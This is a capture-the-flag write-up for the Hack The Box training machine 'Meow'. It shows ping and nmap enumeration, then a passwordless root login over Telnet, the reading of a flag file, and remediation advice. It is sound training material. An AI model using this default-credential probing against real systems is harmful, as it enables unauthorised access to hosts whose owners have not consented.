# Hack The Box - Meow

- **Platform:** Hack The Box
- **Machine:** [Meow](https://hackthebox.com)
- **Difficulty:** Very Easy (Starting Point - Tier 0)
- **Category:** Network Enumeration / Telnet Exploitation

## Description

**Meow** is an introductory networking machine in the Hack The Box Starting Point track. The main objective is to verify network connectivity over the HTB VPN, enumerate exposed services, and exploit an unauthenticated Telnet service configured with passwordless `root` access.

---

## Walkthrough

### 1. Enumeration

Before scanning, verify that the target machine (`10.129.149.116`) is active and reachable over the HTB VPN connection:

```bash
ping 10.129.149.116
```

```text
64 bytes from 10.129.149.116: icmp_seq=1 ttl=63 time=266 ms
--- 10.129.149.116 ping statistics ---
28 packets transmitted, 27 received, 3.57143% packet loss
```

Next, run a service version scan against the target IP using `nmap`:

```bash
sudo nmap -sV 10.129.149.116
```

From the enumeration results, two key pieces of information are gathered:
1. The target replies with `ttl=63`, indicating a Linux host behind one router hop (the VPN gateway).
2. Port `23/tcp` (**Telnet**) is exposed on the target machine.

### 2. Exploitation (Passwordless Telnet Login)

Connect to the target's Telnet service on port `23`:

```bash
telnet 10.129.149.116
```

Testing common default usernames (`admin` and `administration`) fails and times out after 60 seconds:

```text
Meow login: admin
Password: 
Login incorrect
Meow login: administration
Password: 
Login timed out after 60 seconds.
Connection closed by foreign host.
```

Reconnect via `telnet 10.129.149.116` and attempt logging in with the **`root`** username:

```text
Meow login: root
Welcome to Ubuntu 20.04.2 LTS (GNU/Linux 5.4.0-77-generic x86_64)
root@Meow:~#
```

The system immediately grants a `root` shell without prompting for a password.

Once inside the shell, read the `flag.txt` file located in the `root` home directory:

```bash
cat flag.txt
```

---

## Flag

```text
***********************************
```

## Learning Notes

- **Passwordless Administrative Access:** An authentication misconfiguration where privileged accounts like `root` can log into remote management services without requiring a password.
- **High-Latency Nmap Optimization:** When ping times to target servers exceed ~200 ms, add `-v` (verbose) to view open ports immediately as they are discovered, or use `-T4` to speed up scan execution.
- **Remediation:** Disable the cleartext **Telnet** daemon entirely, enforce strong password or key-based authentication, and use encrypted remote access protocols such as **SSH**.
